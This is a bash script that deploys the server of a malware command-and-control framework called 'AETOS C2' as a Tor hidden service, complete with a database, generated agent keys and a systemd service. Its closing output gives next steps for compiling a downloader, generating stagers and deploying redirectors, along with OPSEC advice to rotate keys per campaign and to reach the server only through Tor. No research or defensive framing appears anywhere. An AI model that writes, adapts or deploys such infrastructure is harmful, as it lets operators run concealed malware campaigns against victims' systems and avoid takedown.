#!/bin/bash
# ═══════════════════════════════════════════════════════════════════════════════
# AETOS C2 — Server Deployment Script
# ═══════════════════════════════════════════════════════════════════════════════
# Deploys the C2 server as a Tor Hidden Service on a dedicated host.
#
# Usage:
#   chmod +x deploy_c2.sh
#   sudo ./deploy_c2.sh
#
# Prerequisites:
#   - Debian 12+ or Ubuntu 22.04+
#   - Root access
#   - No previous Tor hidden services (or adjust torrc manually)
# ═══════════════════════════════════════════════════════════════════════════════

set -euo pipefail

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; CYAN='\033[0;36m'; NC='\033[0m'
info()  { echo -e "${CYAN}[*]${NC} $1"; }
ok()    { echo -e "${GREEN}[+]${NC} $1"; }
warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
fail()  { echo -e "${RED}[-]${NC} $1"; exit 1; }

# Validate root
[[ $EUID -ne 0 ]] && fail "This script must be run as root"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
INSTALL_DIR="/opt/aetos_c2"
VENV_DIR="${INSTALL_DIR}/venv"
C2_PORT=8443

info "Deploying AETOS C2 Server..."
echo ""

# ─── System Update ───────────────────────────────────────────────────────────

info "Updating system..."
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get upgrade -y -qq
ok "System updated"

# ─── Install Dependencies ────────────────────────────────────────────────────

info "Installing system dependencies..."
apt-get install -y -qq \
    python3 \
    python3-pip \
    python3-venv \
    postgresql \
    postgresql-contrib \
    tor \
    gcc \
    g++ \
    make \
    cmake \
    strip \
    git \
    ufw
ok "Dependencies installed"

# ─── PostgreSQL Setup ────────────────────────────────────────────────────────

info "Configuring PostgreSQL..."
DB_PASSWORD=$(openssl rand -hex 24)

sudo -u postgres psql -c "CREATE USER aetos WITH PASSWORD '${DB_PASSWORD}';" 2>/dev/null || true
sudo -u postgres psql -c "CREATE DATABASE aetos_c2 OWNER aetos;" 2>/dev/null || true
sudo -u postgres psql -c "GRANT ALL PRIVILEGES ON DATABASE aetos_c2 TO aetos;" 2>/dev/null || true
ok "PostgreSQL configured"

# ─── Install C2 Application ──────────────────────────────────────────────────

info "Installing C2 application..."
mkdir -p "${INSTALL_DIR}"
cp -r "${SCRIPT_DIR}"/* "${INSTALL_DIR}/"

# Create Python virtual environment
python3 -m venv "${VENV_DIR}"
source "${VENV_DIR}/bin/activate"
pip install --quiet --upgrade pip
pip install --quiet -r "${INSTALL_DIR}/requirements.txt"
ok "Python environment configured"

# Create modules and data directories
mkdir -p "${INSTALL_DIR}/modules"
mkdir -p "${INSTALL_DIR}/data"
mkdir -p "${INSTALL_DIR}/build_cache"

# ─── Generate Secrets ────────────────────────────────────────────────────────

info "Generating cryptographic secrets..."
AGENT_PSK=$(openssl rand -hex 32)
JWT_SECRET=$(openssl rand -hex 32)
OP_PASSWORD=$(openssl rand -hex 16)

# Write environment file
cat > "${INSTALL_DIR}/.env" <<EOF
# AETOS C2 Environment Configuration
# Generated: $(date -u +"%Y-%m-%dT%H:%M:%SZ")
# ────────────────────────────────────

# Database
AETOS_DB_URL=postgresql+asyncpg://aetos:${DB_PASSWORD}@127.0.0.1:5432/aetos_c2

# Server
AETOS_PORT=${C2_PORT}

# Authentication
AETOS_AGENT_PSK=${AGENT_PSK}
AETOS_JWT_SECRET=${JWT_SECRET}
AETOS_OP_USER=operator
AETOS_OP_PASS=${OP_PASSWORD}

# Tor
AETOS_HS_DIR=/var/lib/tor/aetos_hidden_service

# Metamorphic Engine
AETOS_COMPILER=gcc

# Logging
AETOS_LOG_LEVEL=INFO
EOF

chmod 600 "${INSTALL_DIR}/.env"
ok "Secrets generated"

# ─── Tor Hidden Service ──────────────────────────────────────────────────────

info "Configuring Tor Hidden Service..."
cat > /etc/tor/torrc <<EOF
# AETOS C2 Tor Configuration
SocksPort 0
Log notice file /var/log/tor/notices.log

# Hidden Service Configuration
HiddenServiceDir /var/lib/tor/aetos_hidden_service
HiddenServicePort ${C2_PORT} 127.0.0.1:${C2_PORT}

# Security hardening
HiddenServiceMaxStreams 100
HiddenServiceMaxStreamsCloseCircuit 1

# Performance
NumCPUs 2
EOF

systemctl restart tor
systemctl enable tor

# Wait for Tor to generate the .onion address
info "Waiting for Tor Hidden Service to initialize..."
sleep 15

ONION_FILE="/var/lib/tor/aetos_hidden_service/hostname"
if [ -f "${ONION_FILE}" ]; then
    ONION_ADDR=$(cat "${ONION_FILE}")
    ok "Hidden Service active: ${ONION_ADDR}"
else
    warn "Hidden Service hostname not yet generated — check /var/lib/tor/aetos_hidden_service/"
    ONION_ADDR="<pending>"
fi

# ─── Systemd Service ─────────────────────────────────────────────────────────

info "Creating systemd service..."
cat > /etc/systemd/system/aetos-c2.service <<EOF
[Unit]
Description=AETOS C2 Server
After=network.target tor.service postgresql.service
Requires=tor.service postgresql.service

[Service]
Type=simple
User=root
WorkingDirectory=${INSTALL_DIR}
EnvironmentFile=${INSTALL_DIR}/.env
ExecStart=${VENV_DIR}/bin/python -m uvicorn server:app --host 127.0.0.1 --port ${C2_PORT} --no-access-log
Restart=always
RestartSec=5

# Security hardening
NoNewPrivileges=false
ProtectSystem=strict
ReadWritePaths=${INSTALL_DIR}/data ${INSTALL_DIR}/build_cache ${INSTALL_DIR}/modules /tmp
PrivateTmp=true

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable aetos-c2
systemctl start aetos-c2

sleep 3
if systemctl is-active --quiet aetos-c2; then
    ok "C2 Server running"
else
    warn "C2 Server may not have started — check: journalctl -u aetos-c2"
fi

# ─── Firewall ────────────────────────────────────────────────────────────────

info "Configuring firewall..."
ufw default deny incoming
ufw default allow outgoing
ufw allow ssh
# C2 port only accessible via Tor (localhost), no need to open it externally
ufw --force enable
ok "Firewall configured (C2 port only accessible via Tor)"

# ─── Summary ─────────────────────────────────────────────────────────────────

echo ""
echo -e "${GREEN}═══════════════════════════════════════════════════════════════${NC}"
echo -e "${GREEN}  AETOS C2 Server Deployment Complete${NC}"
echo -e "${GREEN}═══════════════════════════════════════════════════════════════${NC}"
echo ""
echo "  ┌──────────────────────────────────────────────────────────┐"
echo "  │  CRITICAL — SAVE THESE CREDENTIALS SECURELY             │"
echo "  ├──────────────────────────────────────────────────────────┤"
echo "  │  Onion Address:  ${ONION_ADDR}"
echo "  │  C2 Port:        ${C2_PORT}"
echo "  │  Operator User:  operator"
echo "  │  Operator Pass:  ${OP_PASSWORD}"
echo "  │  Agent PSK:      ${AGENT_PSK}"
echo "  │  DB Password:    ${DB_PASSWORD}"
echo "  └──────────────────────────────────────────────────────────┘"
echo ""
echo "  Services:"
echo "    C2 Server:   $(systemctl is-active aetos-c2)"
echo "    PostgreSQL:  $(systemctl is-active postgresql)"
echo "    Tor:         $(systemctl is-active tor)"
echo ""
echo "  Access:"
echo "    Dashboard:   http://${ONION_ADDR}:${C2_PORT}/ (via Tor Browser)"
echo "    API:         http://${ONION_ADDR}:${C2_PORT}/api/v2/telemetry/"
echo ""
echo -e "${YELLOW}  Next Steps:${NC}"
echo "    1. Copy the Agent PSK to the downloader's config.h"
echo "    2. Copy the Onion address to redirector setup"
echo "    3. Deploy redirector nodes: ./redirector/setup_redirector.sh"
echo "    4. Compile the downloader: cd downloader && ./build.sh"
echo "    5. Generate stagers: python3 stager/generate_stager.py"
echo ""
echo -e "${RED}  OPSEC:${NC}"
echo "    - Never access the C2 from a non-Tor connection"
echo "    - Rotate the Agent PSK per campaign"
echo "    - Monitor /opt/aetos_c2/data/aetos_c2.log"
echo "    - Environment file: ${INSTALL_DIR}/.env (chmod 600)"
echo ""
